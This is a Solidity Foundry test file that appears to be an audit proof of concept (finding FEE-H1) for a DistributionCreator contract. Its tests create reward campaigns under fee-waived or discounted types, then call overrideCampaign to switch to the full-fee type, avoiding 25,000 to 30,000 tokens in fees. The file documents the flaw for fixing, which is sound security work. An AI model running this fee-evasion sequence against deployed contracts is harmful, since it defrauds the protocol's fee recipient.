// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import { console } from "forge-std/console.sol";

import { CampaignParameters } from "../../contracts/DistributionCreator.sol";
import { Fixture, IERC20 } from "../Fixture.t.sol";

/// FEE-H1: campaignType is the fee basis, but overrideCampaign lets the creator change it freely after the
/// fee has been charged. Create under a fee-waived (or cheap) type, then override to the real, full-fee type.
contract FEE_H1_Test is Fixture {
    uint32 constant T_WAIVED = 2; // guardian waived fees: campaignSpecificFees == 1
    uint32 constant T_CHEAP = 3; // guardian promo rate: 0.5%
    uint32 constant T_REAL = 1; // defaultFees: 3%

    uint256 constant AMOUNT = 1_000_000 ether;
    uint256 constant DEFAULT_FEES = 3e7; // 3% in base 1e9
    uint256 constant CHEAP_FEES = 5e6; // 0.5%

    address feeRecipient;
    address distributorAddr;
    uint32 startTs;
    bytes cheapData;
    bytes realData;

    function setUp() public override {
        super.setUp(); // distributor = bob, defaultFees = 1e8 (overridden below)
        distributorAddr = bob;
        feeRecipient = dylan;

        vm.prank(governor);
        creator.setFeeRecipient(feeRecipient);

        vm.startPrank(guardian);
        creator.setFees(DEFAULT_FEES);
        creator.setCampaignFees(T_WAIVED, 1); // waiver
        creator.setCampaignFees(T_CHEAP, CHEAP_FEES);
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(angle);
        amounts[0] = 1e8;
        creator.setRewardTokenMinAmounts(tokens, amounts);
        vm.stopPrank();

        angle.mint(alice, 10 * AMOUNT);
        vm.prank(alice);
        angle.approve(address(creator), type(uint256).max);

        startTs = uint32(block.timestamp + 1 days);
        // Same encodings as the repo's own testUnit_OverrideCampaignDataFromOperator
        cheapData = abi.encode(
            0xbEEfa1aBfEbE621DF50ceaEF9f54FdB73648c92C,
            new address[](0),
            new address[](0),
            "",
            new bytes[](0),
            new bytes[](0),
            hex""
        );
        address[] memory whitelist = new address[](1);
        whitelist[0] = 0x8095806d8753C0443C118D1C5e5eEC472e30BFeC;
        realData = abi.encode(
            0x04C0599Ae5A44757c0af6F9eC3b93da8976c150A,
            2,
            0xa42001D6d2237d2c74108FE360403C4b796B7170,
            whitelist,
            new address[](0),
            hex""
        );
    }

    function _create(uint32 t, bytes memory data) internal returns (bytes32 id) {
        vm.prank(alice);
        id = creator.createCampaign(
            CampaignParameters({
                campaignId: bytes32(0),
                creator: alice,
                rewardToken: address(angle),
                amount: AMOUNT,
                campaignType: t,
                startTimestamp: startTs,
                duration: 30 days,
                campaignData: data
            })
        );
    }

    function _overrideTo(bytes32 id, uint256 storedAmount, uint32 t, bytes memory data) internal {
        vm.prank(alice);
        creator.overrideCampaign(
            id,
            CampaignParameters({
                campaignId: id,
                creator: alice,
                rewardToken: address(angle),
                amount: storedAmount,
                campaignType: t,
                startTimestamp: startTs,
                duration: 30 days,
                campaignData: data
            })
        );
    }

    function _assertOverride(bytes32 id, uint32 expectedType, uint256 expectedAmount, bytes memory expectedData) internal view {
        (, address c, address rt, uint256 amt, uint32 t, uint32 s, uint32 d, bytes memory data) = creator.campaignOverrides(id);
        assertEq(c, alice);
        assertEq(rt, address(angle));
        assertEq(amt, expectedAmount, "override keeps the fee-free amount");
        assertEq(t, expectedType, "override switched to the full-fee type");
        assertEq(s, startTs);
        assertEq(d, 30 days);
        assertEq(keccak256(data), keccak256(expectedData));
    }

    /// Control: creating directly under the real type costs the 3% default fee.
    function test_control_directRealTypePaysFullFee() public {
        uint256 feeBefore = angle.balanceOf(feeRecipient);
        bytes32 id = _create(T_REAL, realData);
        uint256 feePaid = angle.balanceOf(feeRecipient) - feeBefore;
        assertEq(feePaid, (AMOUNT * DEFAULT_FEES) / 1e9); // 30,000
        assertEq(creator.campaign(id).amount, AMOUNT - feePaid); // 970,000 distributed
        console.log("control: fee paid for direct T_REAL campaign (ether)", feePaid / 1e18);
    }

    /// Attack 1: create under the waived type (fee 0), override to the real type.
    function test_attack_waivedTypeThenOverrideToRealType() public {
        uint256 feeBefore = angle.balanceOf(feeRecipient);
        uint256 distBefore = angle.balanceOf(distributorAddr);

        bytes32 id = _create(T_WAIVED, cheapData);
        uint256 feePaid = angle.balanceOf(feeRecipient) - feeBefore;
        assertEq(feePaid, 0, "waived type: no fee");
        assertEq(angle.balanceOf(distributorAddr) - distBefore, AMOUNT, "full amount funded to distributor");
        assertEq(creator.campaign(id).amount, AMOUNT);

        // Same block, before the campaign even starts: turn it into a full-fee type campaign
        _overrideTo(id, AMOUNT, T_REAL, realData);
        _assertOverride(id, T_REAL, AMOUNT, realData);

        uint256 feeDue = (AMOUNT * DEFAULT_FEES) / 1e9;
        uint256 avoided = feeDue - feePaid;
        assertEq(avoided, 30_000 ether);
        // The resulting T_REAL campaign distributes MORE than an honest T_REAL campaign (1,000,000 vs 970,000)
        assertGt(AMOUNT, AMOUNT - feeDue);
        // No fee is ever recomputed or pulled on override
        assertEq(angle.balanceOf(feeRecipient) - feeBefore, 0);
        console.log("waived->real: fee avoided (ether)", avoided / 1e18);
    }

    /// Attack 2: create under a cheaper promo type (0.5%), override to the real type (3%).
    function test_attack_cheapTypeThenOverrideToRealType() public {
        uint256 feeBefore = angle.balanceOf(feeRecipient);
        bytes32 id = _create(T_CHEAP, cheapData);
        uint256 feePaid = angle.balanceOf(feeRecipient) - feeBefore;
        assertEq(feePaid, (AMOUNT * CHEAP_FEES) / 1e9); // 5,000
        uint256 stored = creator.campaign(id).amount;
        assertEq(stored, AMOUNT - feePaid);

        _overrideTo(id, stored, T_REAL, realData);
        _assertOverride(id, T_REAL, stored, realData);

        uint256 feeDue = (AMOUNT * DEFAULT_FEES) / 1e9;
        assertEq(feeDue - feePaid, 25_000 ether);
        assertEq(angle.balanceOf(feeRecipient) - feeBefore, feePaid, "no top-up charged on override");
        console.log("cheap->real: fee avoided (ether)", (feeDue - feePaid) / 1e18);
    }

    /// The override also works after the campaign started (type change is never blocked).
    function test_attack_overrideAfterStartAlsoAccepted() public {
        bytes32 id = _create(T_WAIVED, cheapData);
        vm.warp(startTs + 1 hours);
        _overrideTo(id, AMOUNT, T_REAL, realData);
        _assertOverride(id, T_REAL, AMOUNT, realData);
    }
}
